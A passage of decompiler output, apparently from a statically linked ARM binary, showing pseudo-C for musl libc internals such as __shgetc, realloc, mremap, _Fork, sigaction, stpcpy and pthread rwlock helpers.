      if (uVar18 != 0 || uVar18 < (uVar15 <= uVar16)) {
        do {
          pbVar12 = *(byte **)(param_1 + 4);
          uVar7 = uVar7 << uVar17 | uVar15 << (uVar17 - 0x20 & 0xff) |
                  uVar15 >> (0x20 - uVar17 & 0xff);
          uVar15 = uVar13 | uVar15 << uVar17;
          uVar3 = CONCAT44(uVar7,uVar15);
          if (pbVar12 == *(byte **)(param_1 + 0x68)) {
            uVar13 = __shgetc(param_1);
          }
          else {
            *(byte **)(param_1 + 4) = pbVar12 + 1;
            uVar13 = (uint)*pbVar12;
          }
          uVar13 = (uint)*(byte *)(iVar5 + uVar13 + 0x20599);
          if (param_2 <= uVar13) goto LAB_00020338;
        } while (uVar7 < uVar18 || uVar18 - uVar7 < (uint)(uVar15 <= uVar16));
      }
    }
LAB_000203b0:
    iVar11 = DAT_000207e0;
    iVar5 = DAT_000207dc;
    pbVar12 = *(byte **)(param_1 + 0x68);
    do {
      while( true ) {
        pbVar14 = *(byte **)(param_1 + 4);
        if (pbVar14 != pbVar12) break;
        iVar10 = __shgetc(param_1);
        if (param_2 <= *(byte *)(iVar5 + iVar10 + 0x203c5)) goto LAB_000203ec;
        pbVar12 = *(byte **)(param_1 + 0x68);
      }
      *(byte **)(param_1 + 4) = pbVar14 + 1;
    } while (*(byte *)(iVar11 + (uint)*pbVar14 + 0x203c9) < param_2);
LAB_000203ec:
    piVar9 = __errno_location();
    *piVar9 = 0x22;
    if ((param_5 & 1) != 0) {
      uVar6 = 0;
      uVar4 = CONCAT44(param_6,param_5);
      uVar3 = CONCAT44(param_6,param_5);
      if (*(int *)(param_1 + 0x74) < 0) goto LAB_00020360;
LAB_00020344:
      *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
      goto LAB_00020350;
    }
    if (-1 < *(int *)(param_1 + 0x74)) {
      uVar3 = CONCAT44(param_6,param_5);
      goto LAB_00020344;
    }
    if (uVar6 != 0) {
      uVar4 = CONCAT44(param_6,param_5);
      goto LAB_00020360;
    }
  }
  bVar19 = param_5 == 0;
  param_5 = param_5 - 1;
  param_6 = param_6 - bVar19;
  *piVar9 = 0x22;
LAB_0002021c:
  return CONCAT44(param_6,param_5);
}

// ---- __shlim @ 00020808 ----

void __shlim(int param_1,undefined4 param_2,uint param_3,int param_4)

{
  int iVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  
  iVar3 = *(int *)(param_1 + 4);
  iVar2 = *(int *)(param_1 + 0x2c) - iVar3;
  *(int *)(param_1 + 0x78) = iVar2;
  *(int *)(param_1 + 0x7c) = iVar2 >> 0x1f;
  *(uint *)(param_1 + 0x70) = param_3;
  iVar2 = *(int *)(param_1 + 8);
  *(int *)(param_1 + 0x74) = param_4;
  if ((param_3 != 0 || param_4 != 0) &&
     (uVar4 = iVar2 - iVar3, iVar1 = (int)uVar4 >> 0x1f,
     (int)(param_4 - (iVar1 + (uint)(param_3 < uVar4))) < 0 !=
     (SBORROW4(param_4,iVar1) != SBORROW4(param_4 - iVar1,(uint)(param_3 < uVar4))))) {
    iVar2 = iVar3 + param_3;
  }
  *(int *)(param_1 + 0x68) = iVar2;
  return;
}

// ---- __shgetc @ 00020854 ----

int __shgetc(_IO_FILE *param_1)

{
  int iVar1;
  uint uVar2;
  int iVar3;
  char *pcVar4;
  int iVar5;
  uint uVar6;
  uint uVar7;
  int iVar8;
  char *pcVar9;
  char *pcVar10;
  uint uVar11;
  
  pcVar9 = param_1->_IO_save_end;
  pcVar10 = param_1->_IO_read_ptr;
  uVar6 = (int)pcVar10 - (int)pcVar9;
  uVar2 = *(uint *)param_1->_unused2;
  iVar5 = *(int *)(param_1->_unused2 + 4);
  uVar7 = uVar6 + *(uint *)(param_1->_unused2 + 8);
  iVar8 = *(int *)(param_1->_unused2 + 0xc) + ((int)uVar6 >> 0x1f) +
          (uint)CARRY4(uVar6,*(uint *)(param_1->_unused2 + 8));
  if ((int)(iVar8 - (iVar5 + (uint)(uVar7 < uVar2))) < 0 !=
      (SBORROW4(iVar8,iVar5) != SBORROW4(iVar8 - iVar5,(uint)(uVar7 < uVar2))) ||
      uVar2 == 0 && iVar5 == 0) {
    iVar5 = __uflow(param_1);
    if (-1 < iVar5) {
      uVar2 = *(uint *)param_1->_unused2;
      uVar6 = uVar7 + 1;
      iVar8 = iVar8 + (uint)(0xfffffffe < uVar7);
      pcVar9 = param_1->_IO_read_ptr;
      pcVar10 = param_1->_IO_read_end;
      if (uVar2 != 0 || *(int *)(param_1->_unused2 + 4) != 0) {
        uVar7 = uVar2 - uVar6;
        uVar11 = (int)pcVar10 - (int)pcVar9;
        iVar3 = *(int *)(param_1->_unused2 + 4) - (iVar8 + (uint)(uVar2 < uVar6));
        iVar1 = (int)uVar11 >> 0x1f;
        if ((int)(iVar3 - (iVar1 + (uint)(uVar7 < uVar11))) < 0 !=
            (SBORROW4(iVar3,iVar1) != SBORROW4(iVar3 - iVar1,(uint)(uVar7 < uVar11)))) {
          pcVar10 = pcVar9 + uVar7;
        }
      }
      pcVar4 = param_1->_IO_save_end;
      param_1->__pad5 = (size_t)pcVar10;
      uVar2 = (int)pcVar4 - (int)pcVar9;
      *(uint *)(param_1->_unused2 + 8) = uVar2 + uVar6;
      *(uint *)(param_1->_unused2 + 0xc) = iVar8 + ((int)uVar2 >> 0x1f) + (uint)CARRY4(uVar2,uVar6);
      if (pcVar9 <= pcVar4) {
        pcVar9[-1] = (char)iVar5;
      }
      return iVar5;
    }
    pcVar9 = param_1->_IO_save_end;
    pcVar10 = param_1->_IO_read_ptr;
  }
  uVar2 = (int)pcVar9 - (int)pcVar10;
  param_1->_unused2[0] = -1;
  param_1->_unused2[1] = -1;
  param_1->_unused2[2] = -1;
  param_1->_unused2[3] = -1;
  param_1->_unused2[4] = -1;
  param_1->_unused2[5] = -1;
  param_1->_unused2[6] = -1;
  param_1->_unused2[7] = -1;
  *(uint *)(param_1->_unused2 + 8) = uVar2 + uVar7;
  *(uint *)(param_1->_unused2 + 0xc) = iVar8 + ((int)uVar2 >> 0x1f) + (uint)CARRY4(uVar2,uVar7);
  param_1->__pad5 = (size_t)pcVar10;
  return -1;
}

// ---- set_size @ 00020948 ----

void set_size(int param_1,int param_2,int param_3)

{
  param_3 = (param_2 - param_1) - param_3;
  if ((param_3 != 0) && (*(undefined1 *)(param_2 - param_3) = 0, 4 < param_3)) {
    *(int *)(param_2 + -4) = param_3;
    param_3 = 5;
    *(undefined1 *)(param_2 + -5) = 0;
  }
  *(byte *)(param_1 + -3) = (*(byte *)(param_1 + -3) & 0x1f) + (char)param_3 * ' ';
  return;
}

// ---- __libc_realloc @ 00020984 ----

void * __libc_realloc(void *param_1,uint param_2)

{
  code *pcVar1;
  void *pvVar2;
  int *piVar3;
  int iVar4;
  uint uVar5;
  int iVar6;
  uint uVar7;
  uint uVar8;
  int iVar9;
  uint uVar10;
  uint __new_len;
  bool bVar11;
  bool bVar12;
  
  if (param_1 == (void *)0x0) {
    pvVar2 = (void *)__libc_malloc_impl(param_2);
    return pvVar2;
  }
  if (DAT_00020d5c < param_2) {
    piVar3 = __errno_location();
    pvVar2 = (void *)0x0;
    *piVar3 = 0xc;
  }
  else {
    if (((uint)param_1 & 0xf) != 0) {
      pcVar1 = (code *)software_udf(0,0x20af0);
      (*pcVar1)();
    }
    uVar7 = (uint)*(ushort *)((int)param_1 + -2);
    uVar8 = *(byte *)((int)param_1 + -3) & 0x1f;
    if (*(char *)((int)param_1 + -4) != '\0') {
      if (uVar7 != 0) {
        pcVar1 = (code *)software_udf(0,0x209d4);
        (*pcVar1)();
      }
      uVar7 = *(uint *)((int)param_1 + -8);
      if ((int)uVar7 < 0x10000) {
        pcVar1 = (code *)software_udf(0,0x209e4);
        (*pcVar1)();
      }
    }
    iVar4 = uVar7 * -0x10 + -0x10;
    uVar10 = *(uint *)((int)param_1 + iVar4);
    if ((int)param_1 + iVar4 != *(int *)(uVar10 + 8)) {
      pcVar1 = (code *)software_udf(0,0x20a04);
      (*pcVar1)();
    }
    if ((*(byte *)(uVar10 + 0x14) & 0x1f) < uVar8) {
      pcVar1 = (code *)software_udf(0,0x20a18);
      (*pcVar1)();
    }
    if ((*(uint *)(uVar10 + 0xc) >> uVar8 & 1) != 0) {
      pcVar1 = (code *)software_udf(0,0x20a2c);
      (*pcVar1)();
    }
    if ((*(uint *)(uVar10 + 0x10) >> uVar8 & 1) != 0) {
      pcVar1 = (code *)software_udf(0,0x20a40);
      (*pcVar1)();
    }
    if (((int *)(uVar10 & DAT_00020d60))[1] != *(int *)(DAT_00020d64 + 0x20a5c) ||
        *(int *)(uVar10 & DAT_00020d60) != *(int *)(DAT_00020d64 + 0x20a58)) {
      pcVar1 = (code *)software_udf(0,0x20a70);
      (*pcVar1)();
    }
    uVar5 = *(ushort *)(uVar10 + 0x14) >> 6 & 0x3f;
    if (uVar5 < 0x30) {
      if ((int)uVar7 < (int)(uVar8 * *(ushort *)(DAT_00020d68 + 0x20a98 + uVar5 * 2))) {
        pcVar1 = (code *)software_udf(0,0x20aa4);
        (*pcVar1)();
      }
      uVar5 = (uint)*(ushort *)(DAT_00020d6c + 0x20abc + (*(ushort *)(uVar10 + 0x14) >> 5 & 0x7e));
      if ((int)(uVar8 * uVar5 + uVar5) <= (int)uVar7) {
LAB_00020ad0:
        pcVar1 = (code *)software_udf(0,0x20ad0);
        (*pcVar1)();
      }
    }
    else if ((*(ushort *)(uVar10 + 0x14) & 0xfc0) != 0xfc0) goto LAB_00020ad0;
    if (((*(uint *)(uVar10 + 0x14) & DAT_00020d60) != 0) &&
       (((*(uint *)(uVar10 + 0x14) & 0xfffff00f) >> 4) - 1 < uVar7)) {
      pcVar1 = (code *)software_udf(0,0x20b28);
      (*pcVar1)();
    }
    if (((*(byte *)(uVar10 + 0x14) & 0x1f) == 0) && ((*(uint *)(uVar10 + 0x14) & DAT_00020d60) != 0)
       ) {
      iVar4 = (*(uint *)(uVar10 + 0x14) & 0xfffff000) - 0x10;
    }
    else {
      iVar4 = (uint)*(ushort *)(DAT_00020d70 + 0x20b70 + (*(ushort *)(uVar10 + 0x14) >> 5 & 0x7e))
              << 4;
    }
    uVar7 = (uint)(*(byte *)((int)param_1 + -3) >> 5);
    iVar9 = iVar4 * (*(byte *)((int)param_1 + -3) & 0x1f) + *(int *)(uVar10 + 8) + 0x10;
    iVar6 = iVar9 + iVar4 + -4;
    if (4 < uVar7) {
      if (uVar7 != 5) {
        pcVar1 = (code *)software_udf(0,0x20ba0);
        (*pcVar1)();
      }
      uVar7 = *(uint *)(iVar6 + -4);
      if (uVar7 < 5) {
        pcVar1 = (code *)software_udf(0,0x20bb0);
        (*pcVar1)();
      }
      if (*(char *)(iVar6 + -5) != '\0') {
        pcVar1 = (code *)software_udf(0,0x20bc0);
        (*pcVar1)();
      }
    }
    uVar8 = iVar6 - (int)param_1;
    if (uVar8 < uVar7) {
      pcVar1 = (code *)software_udf(0,0x20bd0);
      (*pcVar1)();
    }
    if (*(char *)(iVar6 - uVar7) != '\0') {
      pcVar1 = (code *)software_udf(0,0x20be4);
      (*pcVar1)();
    }
    if (*(char *)(iVar9 + iVar4 + -4) != '\0') {
      pcVar1 = (code *)software_udf(0,0x20bf4);
      (*pcVar1)();
    }
    if (DAT_00020d74 <= uVar8) {
      uVar8 = DAT_00020d74;
    }
    uVar5 = *(ushort *)(uVar10 + 0x14) >> 6 & 0x3f;
    if (uVar8 < param_2) {
      bVar12 = DAT_00020d74 <= param_2;
      bVar11 = param_2 == DAT_00020d74;
      if (bVar12 && !bVar11) {
        bVar12 = 0x2e < uVar5;
        bVar11 = uVar5 == 0x2f;
      }
      if (bVar12 && !bVar11) {
        if ((*(ushort *)(uVar10 + 0x14) & 0xfc0) != 0xfc0) {
          pcVar1 = (code *)software_udf(0,0x20ca0);
          (*pcVar1)();
        }
        uVar5 = (int)param_1 + ((param_2 + 0x1013) - iVar9);
        __new_len = uVar5 & DAT_00020d60;
        uVar8 = *(uint *)(uVar10 + 0x14) & 0xfffff000;
        pvVar2 = *(void **)(uVar10 + 8);
        if (uVar8 != __new_len) {
          pvVar2 = mremap(pvVar2,uVar8,__new_len,1);
        }
        if (pvVar2 != (void *)0xffffffff) {
          *(uint *)(uVar10 + 0x14) = *(uint *)(uVar10 + 0x14) & 0xfff | uVar5 & 0xfffff000;
          *(void **)(uVar10 + 8) = pvVar2;
          param_1 = (void *)((int)param_1 + (int)pvVar2 + (0x10 - iVar9));
          *(undefined1 *)((int)pvVar2 + (__new_len - 4)) = 0;
          set_size(param_1,(int)pvVar2 + (__new_len - 4),param_2);
          return param_1;
        }
      }
    }
    else {
      uVar8 = param_2 + 3 >> 4;
      if (0x9f < param_2 + 3) {
        uVar10 = uVar8 + 1;
        uVar8 = (0x1e - LZCOUNT(uVar10)) * 4;
        if (*(ushort *)(DAT_00020d78 + (0x1e - LZCOUNT(uVar10)) * 8 + 0x20c3a) < uVar10) {
          uVar8 = uVar8 + 2;
        }
        if (*(ushort *)(DAT_00020d7c + 0x20c60 + uVar8 * 2) < uVar10) {
          uVar8 = uVar8 + 1;
        }
      }
      if ((int)uVar5 <= (int)(uVar8 + 1)) {
        set_size(param_1,iVar6,param_2);
        return param_1;
      }
    }
    pvVar2 = (void *)__libc_malloc_impl(param_2);
    if (pvVar2 != (void *)0x0) {
      uVar7 = (int)(iVar6 - uVar7) - (int)param_1;
      if (param_2 <= uVar7) {
        uVar7 = param_2;
      }
      memcpy(pvVar2,param_1,uVar7);
      __libc_free(param_1);
    }
  }
  return pvVar2;
}

// ---- mremap @ 00020d80 ----

void * mremap(void *__addr,size_t __old_len,size_t __new_len,int __flags,...)

{
  int *piVar1;
  void *pvVar2;
  undefined1 *puVar3;
  
  if (__new_len < 0x7fffffff) {
    pvVar2 = __addr;
    puVar3 = (undefined1 *)__old_len;
    if ((__flags & 2U) != 0) {
      dummy();
      puVar3 = (undefined1 *)register0x00000054;
    }
    software_interrupt(0);
    pvVar2 = (void *)__syscall_ret(__addr,__old_len,__new_len,__flags,pvVar2,puVar3);
  }
  else {
    piVar1 = __errno_location();
    *piVar1 = 0xc;
    pvVar2 = (void *)0xffffffff;
  }
  return pvVar2;
}

// ---- dummy @ 00020df8 ----

void dummy(void)

{
  return;
}

// ---- _Fork @ 00020dfc ----

void _Fork(void)

{
  char *pcVar1;
  int iVar2;
  int iVar3;
  undefined1 auStack_90 [128];
  
  __block_all_sigs(auStack_90);
  dummy(0xffffffff);
  iVar2 = __lock(DAT_00020eb8 + 0x20e28);
  software_interrupt(0);
  if (iVar2 == 0) {
    iVar3 = (**(code **)(DAT_00020ebc + 0x20e44))();
    software_interrupt(0);
    *(undefined4 *)(iVar3 + -0x24) = 0;
    *(int *)(iVar3 + -0x6c) = iVar3 + -0x70;
    *(int *)(iVar3 + -0x60) = iVar3;
    *(undefined4 *)(iVar3 + -0x28) = 0;
    *(int *)(iVar3 + -0x68) = iVar3 + -0x70;
    *(undefined4 *)(DAT_00020ec0 + 0x20e6c) = 0;
    iVar3 = DAT_00020ec4;
    pcVar1 = (char *)(DAT_00020ec4 + 0x20e7b);
    *(undefined4 *)(DAT_00020ec4 + 0x20e7c) = 0;
    if (*pcVar1 != '\0') {
      *(undefined1 *)(iVar3 + 0x20e7b) = 0xff;
    }
  }
  __unlock(DAT_00020ec8 + 0x20e94);
  dummy(iVar2 == 0);
  __restore_sigs(auStack_90);
  __syscall_ret(iVar2);
  return;
}

// ---- __libc_sigaction @ 00020ecc ----

void __libc_sigaction(int param_1,uint *param_2,undefined4 *param_3)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  uint *puVar3;
  uint *extraout_r2;
  undefined4 *extraout_r2_00;
  uint uVar4;
  undefined4 *puVar5;
  code *pcVar6;
  undefined8 uVar7;
  undefined1 auStack_3c [8];
  undefined4 local_34;
  undefined4 local_30;
  undefined1 auStack_28 [12];
  
  if (param_2 != (uint *)0x0) {
    if (1 < *param_2) {
      puVar3 = (uint *)(DAT_0002107c + 0x20f10 + (param_1 - 1U >> 5) * 4);
      puVar5 = (undefined4 *)(DAT_00021080 + 0x20f20);
      do {
        uVar4 = *puVar3;
        puVar2 = (undefined4 *)(1 << (param_1 - 1U & 0x1f) | uVar4);
        do {
          uVar7 = (*(code *)*puVar5)(uVar4,puVar2);
          puVar2 = (undefined4 *)((ulonglong)uVar7 >> 0x20);
          if ((int)uVar7 == 0) {
            uVar1 = 0;
            if ((*(char *)(DAT_00021088 + 0x20f61) == '\0') &&
               (*(int *)(DAT_0002108c + 0x20f74) == 0)) {
              local_30 = 3;
              uVar1 = 1;
              puVar2 = &local_34;
              software_interrupt(0);
              *(int *)(DAT_0002108c + 0x20f74) = 1;
              local_34 = 0;
            }
            if ((param_2[0x21] & 0x10000000) == 0) {
              (**(code **)(DAT_00021090 + 0x20fbc))(uVar1,puVar2);
              pcVar6 = (code *)*extraout_r2_00;
              *(undefined4 *)(DAT_00021094 + 0x20fd4) = 1;
              (*pcVar6)();
            }
            goto LAB_00020fd8;
          }
          puVar3 = extraout_r2;
        } while (uVar4 == *extraout_r2);
      } while( true );
    }
LAB_00020fd8:
    memcpy(auStack_3c,param_2 + 1,8);
  }
  software_interrupt(0);
  puVar5 = param_3;
  if (param_3 != (undefined4 *)0x0) {
    puVar5 = (undefined4 *)0x1;
  }
  if (param_1 != 0) {
    puVar5 = (undefined4 *)0x0;
  }
  if (puVar5 != (undefined4 *)0x0) {
    *param_3 = local_34;
    param_3[0x21] = local_30;
    memcpy(param_3 + 1,auStack_28,8);
  }
  __syscall_ret(param_1);
  return;
}

// ---- sigaction @ 0002109c ----

int sigaction(int __sig,sigaction *__act,sigaction *__oact)

{
  int *piVar1;
  int iVar2;
  int iStack_18;
  sigaction *psStack_14;
  
  iStack_18 = __sig;
  psStack_14 = __act;
  if (__sig - 0x20U < 3 || 0x3f < __sig - 1U) {
    piVar1 = __errno_location();
    iVar2 = -1;
    *piVar1 = 0x16;
  }
  else {
    if (__sig == 6) {
      __block_all_sigs(&iStack_18);
      __lock(DAT_0002113c + 0x21108);
    }
    iVar2 = __libc_sigaction(__sig,__act,__oact);
    if (__sig == 6) {
      __unlock(DAT_00021140 + 0x21130);
      __restore_sigs(&iStack_18);
    }
  }
  return iVar2;
}

// ---- __uflow @ 00021144 ----

int __uflow(_IO_FILE *param_1)

{
  int iVar1;
  uint uVar2;
  undefined4 in_r1;
  _IO_FILE *p_Var3;
  byte local_9;
  
  local_9 = (byte)((uint)in_r1 >> 0x18);
  p_Var3 = param_1;
  iVar1 = __toread();
  if ((iVar1 == 0) &&
     (iVar1 = (*(code *)param_1->_IO_buf_end)(param_1,&local_9,1,param_1->_IO_buf_end,p_Var3),
     iVar1 == 1)) {
    uVar2 = (uint)local_9;
  }
  else {
    uVar2 = 0xffffffff;
  }
  return uVar2;
}

// ---- stpcpy @ 00021188 ----

char * stpcpy(char *__dest,char *__src)

{
  char cVar1;
  uint uVar2;
  int iVar3;
  uint uVar4;
  uint uVar5;
  
  if ((((uint)__src ^ (uint)__dest) & 3) == 0) {
    uVar5 = (uint)__src & 3;
    uVar2 = DAT_00021238;
    iVar3 = DAT_00021234;
    while (DAT_00021234 = iVar3, DAT_00021238 = uVar2, uVar5 != 0) {
      uVar5 = *(uint *)__src;
      *__dest = (char)uVar5;
      if ((char)uVar5 == '\0') {
        return (char *)(uint *)__dest;
      }
      uVar5 = (uint)((int)__src + 1) & 3;
      __dest = (char *)((int)__dest + 1);
      __src = (char *)((int)__src + 1);
      uVar2 = DAT_00021238;
      iVar3 = DAT_00021234;
    }
    uVar5 = *(uint *)__src;
    uVar4 = uVar5 + iVar3 & ~uVar5;
    while ((uVar4 & uVar2) == 0) {
      __src = (char *)((int)__src + 4);
      *(uint *)__dest = uVar5;
      uVar5 = *(uint *)__src;
      __dest = (char *)((int)__dest + 4);
      uVar4 = uVar5 + iVar3 & ~uVar5;
    }
  }
  uVar5 = *(uint *)__src;
  *__dest = (char)uVar5;
  if ((char)uVar5 != '\0') {
    do {
      __dest = (char *)((int)__dest + 1);
      __src = (char *)((int)__src + 1);
      cVar1 = *__src;
      *__dest = cVar1;
    } while (cVar1 != '\0');
    return (char *)(uint *)__dest;
  }
  return (char *)(uint *)__dest;
}

// ---- __timedwait_cp @ 0002123c ----

int __timedwait_cp(undefined4 param_1,undefined4 param_2,undefined4 param_3,uint *param_4,
                  int param_5)

{
  int iVar1;
  uint *puVar2;
  int iVar3;
  int iVar4;
  uint *puVar5;
  uint uVar6;
  bool bVar7;
  uint local_40;
  int local_3c;
  int local_38;
  uint local_30;
  int local_2c;
  int local_28;
  int local_24;
  
  iVar3 = DAT_00021434 + 0x21250;
  if (param_4 == (uint *)0x0) {
    puVar5 = (uint *)0x0;
    iVar1 = 0;
    iVar4 = 0;
    uVar6 = 0;
  }
  else {
    if (DAT_00021438 < param_4[2]) {
      return 0x16;
    }
    puVar5 = &local_40;
    iVar1 = __clock_gettime64(param_3,puVar5);
    if (iVar1 != 0) {
      return 0x16;
    }
    bVar7 = *param_4 < local_40;
    local_40 = *param_4 - local_40;
    local_3c = param_4[1] - (local_3c + (uint)bVar7);
    local_38 = param_4[2] - local_38;
    if (local_38 < 0) {
      bVar7 = local_40 == 0;
      local_40 = local_40 - 1;
      local_3c = local_3c - (uint)bVar7;
      local_38 = local_38 + DAT_0002143c;
    }
    iVar1 = local_3c;
    iVar4 = local_38;
    uVar6 = local_40;
    if (local_3c < 0) {
      return 0x6e;
    }
  }
  if (param_5 != 0) {
    param_5 = 1;
  }
  if (iVar1 + (uint)(0x7fffffff < uVar6) == 0) {
    if (puVar5 == (uint *)0x0) goto LAB_0002142c;
LAB_00021388:
    puVar5 = &local_30;
    local_30 = uVar6;
    local_2c = iVar4;
  }
  else {
    if (puVar5 == (uint *)0x0) {
      puVar2 = (uint *)0x0;
    }
    else {
      local_24 = iVar4 >> 0x1f;
      puVar2 = &local_30;
      local_30 = uVar6;
      local_28 = iVar4;
      local_2c = iVar1;
    }
    iVar1 = __syscall_cp(DAT_00021440,param_1,param_5 << 7,param_2,puVar2,0,0);
    if (iVar1 != -0x26) goto LAB_000213e0;
    if (puVar5 != (uint *)0x0) {
      uVar6 = 0x7fffffff;
      goto LAB_00021388;
    }
LAB_0002142c:
    puVar5 = (uint *)0x0;
  }
  iVar1 = __syscall_cp(0xf0,param_1,param_5 << 7,param_2,puVar5,0,0);
  if (iVar1 == -0x26) {
    iVar1 = __syscall_cp(0xf0,param_1,0,param_2,puVar5,0,0);
  }
LAB_000213e0:
  if (iVar1 == -0x6e || iVar1 == -4) {
    if (iVar1 == -4) {
      iVar1 = **(int **)(iVar3 + DAT_00021444);
      if (iVar1 != 0) {
        iVar1 = 1;
      }
      iVar1 = iVar1 << 2;
    }
    else {
      iVar1 = -iVar1;
    }
  }
  else if (iVar1 == -0x7d) {
    iVar1 = 0x7d;
  }
  else {
    iVar1 = 0;
  }
  return iVar1;
}

// ---- __timedwait @ 00021448 ----

undefined4
__timedwait(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4,
           undefined4 param_5)

{
  undefined4 uVar1;
  int local_1c [2];
  
  pthread_setcancelstate(1,local_1c);
  uVar1 = __timedwait_cp(param_1,param_2,param_3,param_4,param_5);
  pthread_setcancelstate(local_1c[0],(int *)0x0);
  return uVar1;
}

// ---- __set_thread_area @ 000214a4 ----
void __set_thread_area(void)

{
  code *pcVar1;
  int iVar2;
  int iVar3;
  int *piVar4;
  char *pcVar5;
  
  iVar2 = _DAT_ffff0ffc;
  iVar3 = DAT_00021600;
  if ((*(uint *)(DAT_000215d0 + 0x214b4) & 0x8000) == 0) {
    *(int *)(DAT_000215fc + 0x21584) = DAT_00021600;
    *(int *)(DAT_00021604 + 0x21594) = iVar3 + -0x20;
    *(int *)(DAT_00021608 + 0x215a4) = iVar3 + -0x40;
    if (iVar2 < 2) {
      pcVar1 = (code *)software_udf(0,0x215ac);
      (*pcVar1)();
    }
    if (iVar2 == 2) {
      piVar4 = (int *)(DAT_0002160c + 0x215c0);
      iVar3 = DAT_00021610 + 0x215c4;
LAB_00021564:
      *piVar4 = iVar3;
    }
  }
  else {
    *(int *)(DAT_000215d4 + 0x214cc) = DAT_000215d8 + 0x214d0;
    *(int *)(DAT_000215dc + 0x214e0) = DAT_000215e0 + 0x214e4;
    for (piVar4 = *(int **)(DAT_000215e4 + 0x214f8); *piVar4 != 0; piVar4 = piVar4 + 2) {
      if (*piVar4 == 0xf) {
        pcVar5 = (char *)piVar4[1];
        if (((*pcVar5 == 'v') && (pcVar5[1] == '6')) && (9 < (byte)pcVar5[2] - 0x30)) {
          *(int *)(DAT_000215ec + 0x21550) = DAT_000215f0 + 0x21554;
          piVar4 = (int *)(DAT_000215f4 + 0x21564);
          iVar3 = DAT_000215f8 + 0x21568;
          goto LAB_00021564;
        }
        break;
      }
    }
  }
  software_interrupt(0);
  return;
}

// ---- a_cas @ 00021614 ----

int a_cas(int *param_1,int param_2,undefined4 param_3)

{
  undefined4 *puVar1;
  undefined8 uVar2;
  
  puVar1 = (undefined4 *)(DAT_0002165c + 0x21630);
  do {
    uVar2 = (*(code *)*puVar1)(param_2,param_3,param_1);
    param_3 = (undefined4)((ulonglong)uVar2 >> 0x20);
    if ((int)uVar2 == 0) {
      return param_2;
    }
  } while (param_2 == *param_1);
  return *param_1;
}

// ---- __pthread_rwlock_timedwrlock_time64 @ 00021660 ----

uint __pthread_rwlock_timedwrlock_time64(pthread_rwlock_t *param_1,undefined4 param_2)

{
  uint uVar1;
  uint uVar2;
  undefined4 *puVar3;
  undefined4 *extraout_r1;
  int iVar4;
  int extraout_r3;
  uint uVar5;
  
  uVar1 = pthread_rwlock_trywrlock(param_1);
  if (uVar1 == 0x10) {
    iVar4 = 0x65;
    puVar3 = (undefined4 *)(DAT_0002175c + 0x2168c);
    while (((iVar4 != 1 && ((param_1->__data).__lock != 0)) && ((param_1->__data).__nr_readers == 0)
           )) {
      (*(code *)*puVar3)();
      puVar3 = extraout_r1;
      iVar4 = extraout_r3;
    }
    do {
      do {
        uVar1 = pthread_rwlock_trywrlock(param_1);
        if (uVar1 != 0x10) {
          return uVar1;
        }
        uVar1 = (param_1->__data).__lock;
      } while (uVar1 == 0);
      do {
        uVar5 = (param_1->__data).__nr_readers;
        uVar2 = a_cas(&(param_1->__data).__nr_readers,uVar5,uVar5 + 1);
      } while (uVar5 != uVar2);
      a_cas(param_1,uVar1,uVar1 | 0x80000000);
      uVar1 = __timedwait(param_1,uVar1 | 0x80000000,0,param_2,
                          (param_1->__data).__readers_wakeup ^ 0x80);
      do {
        uVar5 = (param_1->__data).__nr_readers;
        uVar2 = a_cas(&(param_1->__data).__nr_readers,uVar5,uVar5 - 1);
      } while (uVar5 != uVar2);
    } while ((uVar1 & 0xfffffffb) == 0);
  }
  return uVar1;
}

// ---- pthread_rwlock_trywrlock @ 00021760 ----

int pthread_rwlock_trywrlock(pthread_rwlock_t *__rwlock)

{
  int iVar1;
  int *extraout_r2;
  undefined4 *puVar2;
  
  puVar2 = (undefined4 *)(DAT_0002179c + 0x21774);
  do {
    iVar1 = (*(code *)*puVar2)(0,0x7fffffff);
    if (iVar1 == 0) {
      return 0;
    }
  } while (*extraout_r2 == 0);
  return 0x10;
}

// ---- pthread_setcancelstate @ 000217a0 ----

int pthread_setcancelstate(int __state,int *__oldstate)

{
  uint *puVar1;
  undefined1 extraout_r3;
  undefined8 uVar2;
  
  if (2 < (uint)__state) {
    return 0x16;
  }
  uVar2 = (**(code **)(DAT_000217e4 + 0x217c0))();
  puVar1 = (uint *)((ulonglong)uVar2 >> 0x20);
  if (puVar1 != (uint *)0x0) {
    *puVar1 = (uint)*(byte *)((int)uVar2 + -0x50);
  }
  *(undefined1 *)((int)uVar2 + -0x50) = extraout_r3;
  return 0;
}

// ---- __nanosleep_time64 @ 000217e8 ----

void __nanosleep_time64(undefined4 param_1,undefined4 param_2)

{
  int iVar1;
  
  iVar1 = __clock_nanosleep(0,0,param_1,param_2);
  __syscall_ret(-iVar1);
  return;
}

// ---- __restore @ 0002180c ----

uint __restore(uint *param_1)

{
  uint uVar1;
  
  software_interrupt(0);
  software_interrupt(0);
  param_1[0x12] = param_1[0x12] - 1 | param_1[0x12];
  if (param_1[5] != param_1[7]) {
    (*(code *)param_1[9])(param_1,0);
  }
  uVar1 = *param_1;
  param_1[4] = 0;
  param_1[7] = 0;
  param_1[5] = 0;
  if ((uVar1 & 4) != 0) {
    *param_1 = uVar1 | 0x20;
    return 0xffffffff;
  }
  uVar1 = uVar1 & 0x10;
  if (uVar1 != 0) {
    uVar1 = 0xffffffff;
  }
  param_1[2] = param_1[0xb] + param_1[0xc];
  param_1[1] = param_1[0xb] + param_1[0xc];
  return uVar1;
}

// ---- __restore_rt @ 00021814 ----

uint __restore_rt(uint *param_1)

{
  uint uVar1;
  
  software_interrupt(0);
  param_1[0x12] = param_1[0x12] - 1 | param_1[0x12];
  if (param_1[5] != param_1[7]) {
    (*(code *)param_1[9])(param_1,0);
  }
  uVar1 = *param_1;
  param_1[4] = 0;
  param_1[7] = 0;
  param_1[5] = 0;
  if ((uVar1 & 4) != 0) {
    *param_1 = uVar1 | 0x20;
    return 0xffffffff;
  }
  uVar1 = uVar1 & 0x10;
  if (uVar1 != 0) {
    uVar1 = 0xffffffff;
  }
  param_1[2] = param_1[0xb] + param_1[0xc];
  param_1[1] = param_1[0xb] + param_1[0xc];
  return uVar1;
}

// ---- __toread @ 0002181c ----

uint __toread(uint *param_1)

{
  uint uVar1;
  
  param_1[0x12] = param_1[0x12] - 1 | param_1[0x12];
  if (param_1[5] != param_1[7]) {
    (*(code *)param_1[9])(param_1,0);
  }
  uVar1 = *param_1;
  param_1[4] = 0;
